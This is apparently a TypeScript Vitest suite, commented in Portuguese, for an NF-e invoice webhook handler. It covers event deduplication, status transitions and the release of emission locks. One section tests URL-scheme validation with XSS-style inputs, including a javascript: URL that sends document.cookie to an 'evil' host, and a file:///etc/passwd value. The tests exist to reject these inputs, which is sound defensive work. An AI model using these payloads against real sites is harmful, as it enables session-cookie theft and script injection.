// @vitest-environment node
import { describe, it, expect, vi, beforeEach } from 'vitest';

/**
 * Mocks no nível de fronteira: `processarEventoFiscal` orquestra leituras e
 * escritas em três tabelas (`webhook_eventos`, `notas_fiscais`,
 * `integracao_requisicoes`) mais um insert em `audit_logs`. `podeTransicionar`
 * NÃO é mockada — é lógica de domínio pura, já coberta em invoices.test.ts, e
 * mocá-la aqui esconderia justamente o tipo de bug que a máquina de estados
 * existe para pegar (mesma convenção de tests/actions/notas-fiscais.test.ts, C14).
 *
 * O mock de `db` importa o schema real dentro da fábrica (fábrica assíncrona,
 * suportada pelo vitest) para poder despachar `update(table)` pela IDENTIDADE
 * da tabela — a mesma referência que webhook-handler.ts importa, já que o
 * módulo do schema não é mockado. Para os SELECTs, que não recebem a tabela
 * de volta no formato usado aqui, o despacho é pela FORMA da cadeia: só
 * `notas_fiscais` usa `.orderBy()` antes de `.limit()`; `webhook_eventos` e
 * `integracao_requisicoes` usam `.limit()` direto, distinguidos pela ORDEM —
 * o código sempre busca o evento primeiro e, só depois de achar a nota, busca
 * a trava — a mesma ordem que este mock reproduz.
 */

const webhookEventoSelectMock = vi.fn();
const travaSelectMock = vi.fn();
const notaSelectMock = vi.fn();

const webhookEventoUpdateMock = vi.fn();
const notaUpdateMock = vi.fn();
const travaUpdateMock = vi.fn();
const auditInsertMock = vi.fn();

let semOrderByChamadas = 0;

vi.mock('@/lib/db/client', async () => {
  const schema = await import('@/db/schema/notas-fiscais');

  return {
    db: {
      select: () => ({
        from: () => ({
          where: () => ({
            limit: () => {
              semOrderByChamadas += 1;
              return semOrderByChamadas === 1
                ? webhookEventoSelectMock()
                : travaSelectMock();
            },
            orderBy: () => ({ limit: () => notaSelectMock() }),
          }),
        }),
      }),
      update: (table: unknown) => ({
        set: (valores: unknown) => ({
          where: () => {
            if (table === schema.webhookEventos) {
              return Promise.resolve(webhookEventoUpdateMock(valores));
            }
            if (table === schema.notasFiscais) {
              return Promise.resolve(notaUpdateMock(valores));
            }
            if (table === schema.integracaoRequisicoes) {
              return Promise.resolve(travaUpdateMock(valores));
            }
            throw new Error('update() em tabela inesperada no mock de teste');
          },
        }),
      }),
      insert: () => ({
        values: (valores: unknown) => Promise.resolve(auditInsertMock(valores)),
      }),
    },
  };
});

import {
  extrairIdentificadores,
  processarEventoFiscal,
} from '@/lib/integrations/base-erp/webhook-handler';

const EVENTO_AUTORIZADO = {
  id: 'evt-db-1',
  provider: 'BASE_ERP',
  eventId: 'evt_00001',
  eventType: 'INVOICE_NFE_AUTHORIZED',
  payload: {
    id: 'evt_00001',
    event: 'INVOICE_NFE_AUTHORIZED',
    externalReference: 'VENDA-000001',
    invoice: {
      number: '123',
      series: '1',
      accessKey: '35200812345000',
      protocol: '135200000000000',
      xmlUrl: 'https://base.erp/xml/123',
      danfeUrl: 'https://base.erp/danfe/123',
    },
  },
  processedAt: null,
  erroProcessamento: null,
  createdAt: new Date(),
};

const EVENTO_ERRO = {
  ...EVENTO_AUTORIZADO,
  id: 'evt-db-2',
  eventId: 'evt_00002',
  eventType: 'INVOICE_NFE_ERROR',
  payload: {
    id: 'evt_00002',
    event: 'INVOICE_NFE_ERROR',
    externalReference: 'VENDA-000001',
    error: { code: 'REJEICAO_SEFAZ', message: 'CPF do destinatário inválido' },
  },
};

const EVENTO_CRIADO = {
  ...EVENTO_AUTORIZADO,
  id: 'evt-db-3',
  eventId: 'evt_00003',
  eventType: 'INVOICE_NFE_CREATED',
  payload: {
    id: 'evt_00003',
    event: 'INVOICE_NFE_CREATED',
    externalReference: 'VENDA-000001',
  },
};

const NOTA_REQUESTED = {
  id: 'nota-1',
  vendaId: 'venda-1',
  status: 'NFE_REQUESTED',
  externalReference: 'VENDA-000001',
  ativo: true,
  createdAt: new Date(),
};

const TRAVA_INDETERMINADA = {
  id: 'trava-1',
  provider: 'BASE_ERP',
  operation: 'EMIT_INVOICE',
  entityId: 'venda-1',
  status: 'INDETERMINADO',
  createdAt: new Date(Date.now() - 60_000),
};

describe('extrairIdentificadores', () => {
  it('lê id e event no formato raiz', () => {
    const r = extrairIdentificadores({
      id: 'evt_123',
      event: 'INVOICE_NFE_AUTHORIZED',
      externalReference: 'VENDA-000001',
    });
    // I-4: a chave sempre compõe tipo + id. O id sozinho voltou a ser o que
    // ele de fato é — um identificador cujo escopo a spec não documenta.
    expect(r.eventId).toBe('INVOICE_NFE_AUTHORIZED:evt_123');
    expect(r.eventType).toBe('INVOICE_NFE_AUTHORIZED');
    expect(r.externalReference).toBe('VENDA-000001');
  });

  it('lê externalReference aninhado em invoice', () => {
    const r = extrairIdentificadores({
      id: 'evt_124',
      event: 'INVOICE_NFE_ERROR',
      invoice: { externalReference: 'VENDA-000002' },
    });
    expect(r.externalReference).toBe('VENDA-000002');
  });

  it('deriva um eventId estável quando o payload não traz id', () => {
    const payload = {
      event: 'INVOICE_NFE_CREATED',
      externalReference: 'VENDA-000003',
    };
    const a = extrairIdentificadores(payload);
    const b = extrairIdentificadores(payload);
    // Mesmo evento → mesma chave → deduplicação continua funcionando
    expect(a.eventId).toBe(b.eventId);
    expect(a.eventId).toContain('VENDA-000003');
  });

  // ── I-4: a chave de deduplicação não pode colapsar eventos distintos ──────
  describe('I-4: composição do eventId', () => {
    // A asserção que sustenta a correção: a spec não documenta o schema do
    // payload, então `p.id` pode perfeitamente ser o id da NOTA ou do PEDIDO,
    // não do evento. Se for, CREATED/AUTHORIZED/ERROR da mesma nota
    // compartilhavam eventId, o unique (provider, event_id) respondia
    // "200 (duplicado)" e o AUTHORIZED era descartado em silêncio — a nota
    // ficava presa em NFE_PROCESSING para sempre.
    it('eventos de tipos diferentes com o MESMO id não colapsam na mesma chave', () => {
      const criado = extrairIdentificadores({
        id: 'nf_777',
        event: 'INVOICE_NFE_CREATED',
        externalReference: 'VENDA-000004',
      });
      const autorizado = extrairIdentificadores({
        id: 'nf_777',
        event: 'INVOICE_NFE_AUTHORIZED',
        externalReference: 'VENDA-000004',
      });
      const erro = extrairIdentificadores({
        id: 'nf_777',
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000004',
      });

      expect(new Set([criado.eventId, autorizado.eventId, erro.eventId]).size).toBe(3);
    });

    it('a reentrega do MESMO evento continua gerando a mesma chave (dedup legítima preservada)', () => {
      const payload = {
        id: 'evt_555',
        event: 'INVOICE_NFE_AUTHORIZED',
        externalReference: 'VENDA-000005',
      };

      expect(extrairIdentificadores(payload).eventId).toBe(
        extrairIdentificadores({ ...payload }).eventId,
      );
    });

    // Segundo vetor do I-4, no fallback: rejeição → reemissão → nova
    // rejeição são DOIS eventos distintos, do mesmo tipo, para a mesma
    // venda. Com a chave derivada só de tipo+referência, a segunda rejeição
    // era descartada como duplicada e o operador ficava com a mensagem
    // errada na tela.
    it('sem id no payload, dois eventos distintos do mesmo tipo para a mesma venda geram chaves diferentes', () => {
      const primeiraRejeicao = extrairIdentificadores({
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000006',
        error: { code: '539', message: 'Duplicidade de NF-e' },
      });
      const segundaRejeicao = extrairIdentificadores({
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000006',
        error: { code: '225', message: 'Falha no schema do XML' },
      });

      expect(primeiraRejeicao.eventId).not.toBe(segundaRejeicao.eventId);
    });

    it('sem id no payload, a reentrega byte a byte idêntica continua deduplicando', () => {
      const payload = {
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000007',
        error: { code: '539', message: 'Duplicidade de NF-e' },
      };

      expect(extrairIdentificadores(payload).eventId).toBe(
        extrairIdentificadores(JSON.parse(JSON.stringify(payload))).eventId,
      );
    });
  });

  describe('canonicalizacao do hash no ramo derivado', () => {
    it('a mesma entrega com as chaves do payload em ordem diferente produz a mesma chave', () => {
      const ordemA = {
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000008',
        error: { code: '539', message: 'Duplicidade de NF-e' },
      };
      const ordemB = {
        error: { message: 'Duplicidade de NF-e', code: '539' },
        externalReference: 'VENDA-000008',
        event: 'INVOICE_NFE_ERROR',
      };

      expect(extrairIdentificadores(ordemA).eventId).toBe(
        extrairIdentificadores(ordemB).eventId,
      );
    });

    it('payloads genuinamente diferentes continuam produzindo chaves diferentes', () => {
      const primeiro = {
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000009',
        error: { code: '539', message: 'Duplicidade de NF-e' },
      };
      const segundo = {
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000009',
        error: { code: '539', message: 'Mensagem diferente da SEFAZ' },
      };

      expect(extrairIdentificadores(primeiro).eventId).not.toBe(
        extrairIdentificadores(segundo).eventId,
      );
    });

    it('arrays com os mesmos elementos em ordem diferente continuam sendo chaves diferentes', () => {
      const ordemA = {
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000010',
        itens: [{ sku: 'A' }, { sku: 'B' }],
      };
      const ordemB = {
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000010',
        itens: [{ sku: 'B' }, { sku: 'A' }],
      };

      expect(extrairIdentificadores(ordemA).eventId).not.toBe(
        extrairIdentificadores(ordemB).eventId,
      );
    });
  });

  describe('log de WARN no ramo derivado', () => {
    it('dispara WARN quando o payload nao traz id', () => {
      const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {});

      extrairIdentificadores({
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000011',
      });

      expect(warnSpy).toHaveBeenCalledTimes(1);
      expect(warnSpy.mock.calls[0][0]).toMatch(/sem id no payload/);

      warnSpy.mockRestore();
    });

    it('nao dispara WARN quando o payload traz id', () => {
      const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {});

      extrairIdentificadores({
        id: 'evt_999',
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000012',
      });

      expect(warnSpy).not.toHaveBeenCalled();

      warnSpy.mockRestore();
    });

    it('o WARN nao inclui o payload inteiro, so campos de diagnostico', () => {
      const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {});

      extrairIdentificadores({
        event: 'INVOICE_NFE_ERROR',
        externalReference: 'VENDA-000013',
        dadoSensivelHipotetico: 'nao-pode-vazar-no-log',
      });

      const contexto = warnSpy.mock.calls[0][1];
      expect(JSON.stringify(contexto)).not.toMatch(/nao-pode-vazar-no-log/);

      warnSpy.mockRestore();
    });
  });

  it('não quebra com payload vazio', () => {
    const r = extrairIdentificadores({});
    expect(r.eventType).toBe('DESCONHECIDO');
    expect(r.externalReference).toBeNull();
  });
});

describe('processarEventoFiscal', () => {
  beforeEach(() => {
    vi.restoreAllMocks();
    // vi.restoreAllMocks() não zera o histórico de vi.fn() simples (C10) —
    // limpa explicitamente os mocks usados para contar chamadas.
    webhookEventoSelectMock.mockClear();
    travaSelectMock.mockClear();
    notaSelectMock.mockClear();
    webhookEventoUpdateMock.mockClear();
    notaUpdateMock.mockClear();
    travaUpdateMock.mockClear();
    auditInsertMock.mockClear();
    semOrderByChamadas = 0;

    webhookEventoSelectMock.mockResolvedValue([EVENTO_AUTORIZADO]);
    notaSelectMock.mockResolvedValue([NOTA_REQUESTED]);
    // Sem trava pendurada por padrão — cada teste de reconciliação liga isto
    // explicitamente.
    travaSelectMock.mockResolvedValue([]);
    webhookEventoUpdateMock.mockResolvedValue(undefined);
    notaUpdateMock.mockResolvedValue(undefined);
    travaUpdateMock.mockResolvedValue(undefined);
    auditInsertMock.mockResolvedValue(undefined);
  });

  it('sai sem tocar nada quando o evento já foi processado', async () => {
    webhookEventoSelectMock.mockResolvedValue([
      { ...EVENTO_AUTORIZADO, processedAt: new Date() },
    ]);

    await processarEventoFiscal('evt-db-1');

    expect(notaSelectMock).not.toHaveBeenCalled();
    expect(webhookEventoUpdateMock).not.toHaveBeenCalled();
  });

  it('transiciona a nota para NFE_AUTHORIZED e grava os dados fiscais retornados', async () => {
    await processarEventoFiscal('evt-db-1');

    expect(notaUpdateMock).toHaveBeenCalledTimes(1);
    const patch = notaUpdateMock.mock.calls[0][0];
    expect(patch.status).toBe('NFE_AUTHORIZED');
    expect(patch.numero).toBe('123');
    expect(patch.chaveAcesso).toBe('35200812345000');
    expect(patch.authorizedAt).toBeInstanceOf(Date);

    expect(auditInsertMock).toHaveBeenCalledTimes(1);
    expect(auditInsertMock.mock.calls[0][0].acao).toBe('INVOICE_NFE_AUTHORIZED');

    expect(webhookEventoUpdateMock).toHaveBeenCalledTimes(1);
    expect(webhookEventoUpdateMock.mock.calls[0][0].processedAt).toBeInstanceOf(
      Date,
    );

    // As URLs https do payload legítimo continuam passando.
    expect(patch.xmlUrl).toBe('https://base.erp/xml/123');
    expect(patch.danfeUrl).toBe('https://base.erp/danfe/123');
  });

  // ── I-3: URL do webhook não pode virar href sem validação de esquema ──────
  describe('I-3: esquema das URLs de XML/DANFE', () => {
    function eventoComUrls(xmlUrl: unknown, danfeUrl: unknown) {
      return [
        {
          ...EVENTO_AUTORIZADO,
          payload: {
            ...EVENTO_AUTORIZADO.payload,
            invoice: {
              ...EVENTO_AUTORIZADO.payload.invoice,
              xmlUrl,
              danfeUrl,
            },
          },
        },
      ];
    }

    // A asserção que sustenta a correção: o valor NÃO chega ao patch.
    // Verificar só que "a nota foi atualizada" passaria com o bug intacto.
    it('descarta javascript: em xmlUrl e danfeUrl em vez de persistir', async () => {
      webhookEventoSelectMock.mockResolvedValue(
        eventoComUrls(
          'javascript:fetch("https://evil/"+document.cookie)',
          'javascript:alert(1)',
        ),
      );

      await processarEventoFiscal('evt-db-1');

      const patch = notaUpdateMock.mock.calls[0][0];
      expect(patch.status).toBe('NFE_AUTHORIZED');
      expect(patch.xmlUrl).toBeNull();
      expect(patch.danfeUrl).toBeNull();
    });

    it.each(['data:text/html,<script>alert(1)</script>', 'vbscript:msgbox', '/xml/123', 'file:///etc/passwd'])(
      'descarta %s',
      async (valor) => {
        webhookEventoSelectMock.mockResolvedValue(eventoComUrls(valor, valor));

        await processarEventoFiscal('evt-db-1');

        const patch = notaUpdateMock.mock.calls[0][0];
        expect(patch.xmlUrl).toBeNull();
        expect(patch.danfeUrl).toBeNull();
      },
    );
  });

  it('grava erroCodigo/erroMensagem quando o evento é INVOICE_NFE_ERROR', async () => {
    webhookEventoSelectMock.mockResolvedValue([EVENTO_ERRO]);

    await processarEventoFiscal('evt-db-2');

    expect(notaUpdateMock).toHaveBeenCalledTimes(1);
    const patch = notaUpdateMock.mock.calls[0][0];
    expect(patch.status).toBe('NFE_ERROR');
    expect(patch.erroCodigo).toBe('REJEICAO_SEFAZ');
    expect(patch.erroMensagem).toBe('CPF do destinatário inválido');
  });

  it('marca processado sem transicionar quando a nota já está no status do evento (entrega duplicada)', async () => {
    notaSelectMock.mockResolvedValue([
      { ...NOTA_REQUESTED, status: 'NFE_AUTHORIZED' },
    ]);

    await processarEventoFiscal('evt-db-1');

    expect(notaUpdateMock).not.toHaveBeenCalled();
    expect(webhookEventoUpdateMock).toHaveBeenCalledTimes(1);
    expect(webhookEventoUpdateMock.mock.calls[0][0].erroProcessamento).toBeUndefined();
  });

  it('marca processado com erro quando a transição não é permitida pela máquina de estados', async () => {
    notaSelectMock.mockResolvedValue([
      { ...NOTA_REQUESTED, status: 'NFE_CANCELLED' },
    ]);

    await processarEventoFiscal('evt-db-1');

    expect(notaUpdateMock).not.toHaveBeenCalled();
    expect(webhookEventoUpdateMock).toHaveBeenCalledTimes(1);
    expect(webhookEventoUpdateMock.mock.calls[0][0].erroProcessamento).toMatch(
      /não é permitida/,
    );
  });

  // ── Correção: ORDER_CREATED aceita eventos fiscais diretos ──────────────
  //
  // Antes desta correção, `TRANSICOES_VALIDAS.ORDER_CREATED` continha só
  // `NFE_REQUESTED`. Isso descartava em definitivo qualquer evento fiscal
  // que chegasse enquanto a nota ainda estivesse em ORDER_CREATED — a janela
  // real entre `garantirNotaEmOrderCreated` e `finalizarComoRequested`
  // (app/actions/notas-fiscais.ts): se `emitirNfe` estoura timeout mas o
  // Base ERP processou a solicitação mesmo assim, o webhook chegava aqui e
  // era jogado fora (o Base ERP não reentrega algo que já recebeu 200). Ver
  // docs/nfe-base-erp.md, seção 5.
  describe('correção: ORDER_CREATED aceita eventos fiscais diretos (antes só aceitava NFE_REQUESTED)', () => {
    it('processa INVOICE_NFE_CREATED com a nota em ORDER_CREATED em vez de descartar', async () => {
      webhookEventoSelectMock.mockResolvedValue([EVENTO_CRIADO]);
      notaSelectMock.mockResolvedValue([{ ...NOTA_REQUESTED, status: 'ORDER_CREATED' }]);

      await processarEventoFiscal(EVENTO_CRIADO.id);

      // ASSERÇÃO QUE SUSTENTA O PESO #1: a nota avança de verdade. Antes da
      // correção, `podeTransicionar('ORDER_CREATED', 'NFE_PROCESSING')` era
      // falso e este update nunca acontecia — reverter a mudança do mapa
      // derruba esta asserção para "not called".
      expect(notaUpdateMock).toHaveBeenCalledTimes(1);
      expect(notaUpdateMock.mock.calls[0][0].status).toBe('NFE_PROCESSING');

      // ASSERÇÃO QUE SUSTENTA O PESO #2: o evento é marcado processado SEM o
      // erro de transição — é isto que distingue "processado" (correção) de
      // "descartado em definitivo" (bug). Sem a correção, este valor seria a
      // string 'Transição ORDER_CREATED → NFE_PROCESSING não é permitida.'.
      expect(webhookEventoUpdateMock).toHaveBeenCalledTimes(1);
      expect(
        webhookEventoUpdateMock.mock.calls[0][0].erroProcessamento,
      ).toBeUndefined();
    });

    it('processa INVOICE_NFE_AUTHORIZED com a nota em ORDER_CREATED e grava os dados fiscais em vez de descartar', async () => {
      // EVENTO_AUTORIZADO já é o default de webhookEventoSelectMock (beforeEach).
      notaSelectMock.mockResolvedValue([{ ...NOTA_REQUESTED, status: 'ORDER_CREATED' }]);

      await processarEventoFiscal('evt-db-1');

      // ASSERÇÃO QUE SUSTENTA O PESO #1: a nota transiciona e os dados
      // fiscais reais (chave de acesso, protocolo, etc.) são gravados. Antes
      // da correção, `podeTransicionar('ORDER_CREATED', 'NFE_AUTHORIZED')`
      // era falso — este é exatamente o cenário do timeout descrito no
      // relatório: a NF-e existe e é válida na SEFAZ, mas sem a correção o
      // sistema nunca grava esse fato.
      expect(notaUpdateMock).toHaveBeenCalledTimes(1);
      const patch = notaUpdateMock.mock.calls[0][0];
      expect(patch.status).toBe('NFE_AUTHORIZED');
      expect(patch.chaveAcesso).toBe('35200812345000');
      expect(patch.authorizedAt).toBeInstanceOf(Date);

      // ASSERÇÃO QUE SUSTENTA O PESO #2: sem o erro de transição — o evento
      // foi processado, não descartado.
      expect(webhookEventoUpdateMock).toHaveBeenCalledTimes(1);
      expect(
        webhookEventoUpdateMock.mock.calls[0][0].erroProcessamento,
      ).toBeUndefined();
    });

    it('processa INVOICE_NFE_ERROR com a nota em ORDER_CREATED e grava o motivo da rejeição em vez de descartar', async () => {
      webhookEventoSelectMock.mockResolvedValue([EVENTO_ERRO]);
      notaSelectMock.mockResolvedValue([{ ...NOTA_REQUESTED, status: 'ORDER_CREATED' }]);

      await processarEventoFiscal(EVENTO_ERRO.id);

      // ASSERÇÃO QUE SUSTENTA O PESO: o motivo real da rejeição da SEFAZ é
      // gravado. Sem a correção, esse texto (a única cópia que existe dele)
      // seria perdido — o evento marcado como "Transição ... não é
      // permitida" e o payload nunca reaproveitado.
      expect(notaUpdateMock).toHaveBeenCalledTimes(1);
      const patch = notaUpdateMock.mock.calls[0][0];
      expect(patch.status).toBe('NFE_ERROR');
      expect(patch.erroMensagem).toBe('CPF do destinatário inválido');

      expect(webhookEventoUpdateMock).toHaveBeenCalledTimes(1);
      expect(
        webhookEventoUpdateMock.mock.calls[0][0].erroProcessamento,
      ).toBeUndefined();
    });
  });

  // ── Reconciliação herdada da Tarefa 5 ───────────────────────────────────
  // emitirNfeAction recusa nova emissão enquanto a trava EMIT_INVOICE da
  // venda estiver INDETERMINADO (C20) ou PENDING órfã (C21). A chegada de
  // QUALQUER evento fiscal desta venda prova que o Base ERP recebeu o POST
  // /invoice original — por isso o webhook precisa destravar essa linha.
  describe('reconciliação da trava de emissão (integracao_requisicoes)', () => {
    it('libera a trava quando ela está em INDETERMINADO', async () => {
      travaSelectMock.mockResolvedValue([TRAVA_INDETERMINADA]);

      await processarEventoFiscal('evt-db-1');

      expect(travaUpdateMock).toHaveBeenCalledTimes(1);
      const patch = travaUpdateMock.mock.calls[0][0];
      expect(patch.status).toBe('SUCCESS');
      expect(patch.responsePayload).toMatchObject({
        reconciliadoViaWebhook: true,
        webhookEventoId: EVENTO_AUTORIZADO.id,
      });
    });

    it('libera a trava quando ela está em PENDING (órfã — nenhuma tentativa nova depois do webhook)', async () => {
      travaSelectMock.mockResolvedValue([
        { ...TRAVA_INDETERMINADA, status: 'PENDING' },
      ]);

      await processarEventoFiscal('evt-db-1');

      expect(travaUpdateMock).toHaveBeenCalledTimes(1);
      expect(travaUpdateMock.mock.calls[0][0].status).toBe('SUCCESS');
    });

    it('NÃO mexe na trava quando ela já está em SUCCESS', async () => {
      travaSelectMock.mockResolvedValue([
        { ...TRAVA_INDETERMINADA, status: 'SUCCESS' },
      ]);

      await processarEventoFiscal('evt-db-1');

      expect(travaUpdateMock).not.toHaveBeenCalled();
    });

    it('NÃO mexe na trava quando ela já está em ERROR (já permite retry por conta própria)', async () => {
      travaSelectMock.mockResolvedValue([
        { ...TRAVA_INDETERMINADA, status: 'ERROR' },
      ]);

      await processarEventoFiscal('evt-db-1');

      expect(travaUpdateMock).not.toHaveBeenCalled();
    });

    it('não quebra quando não existe nenhuma linha de trava para a venda', async () => {
      travaSelectMock.mockResolvedValue([]);

      await expect(processarEventoFiscal('evt-db-1')).resolves.toBeUndefined();
      expect(travaUpdateMock).not.toHaveBeenCalled();
    });

    it('libera a trava mesmo quando o evento é uma entrega duplicada (nota já no status alvo)', async () => {
      notaSelectMock.mockResolvedValue([
        { ...NOTA_REQUESTED, status: 'NFE_AUTHORIZED' },
      ]);
      travaSelectMock.mockResolvedValue([TRAVA_INDETERMINADA]);

      await processarEventoFiscal('evt-db-1');

      // A nota não é tocada de novo (já está no status alvo)...
      expect(notaUpdateMock).not.toHaveBeenCalled();
      // ...mas a trava é liberada mesmo assim: o evento prova que o Base ERP
      // recebeu a solicitação, independente de a nota já ter sido atualizada.
      expect(travaUpdateMock).toHaveBeenCalledTimes(1);
      expect(travaUpdateMock.mock.calls[0][0].status).toBe('SUCCESS');
    });

    it('libera a trava mesmo quando a transição da nota não é permitida', async () => {
      notaSelectMock.mockResolvedValue([
        { ...NOTA_REQUESTED, status: 'NFE_CANCELLED' },
      ]);
      travaSelectMock.mockResolvedValue([TRAVA_INDETERMINADA]);

      await processarEventoFiscal('evt-db-1');

      expect(notaUpdateMock).not.toHaveBeenCalled();
      expect(travaUpdateMock).toHaveBeenCalledTimes(1);
      expect(travaUpdateMock.mock.calls[0][0].status).toBe('SUCCESS');
    });
  });
});
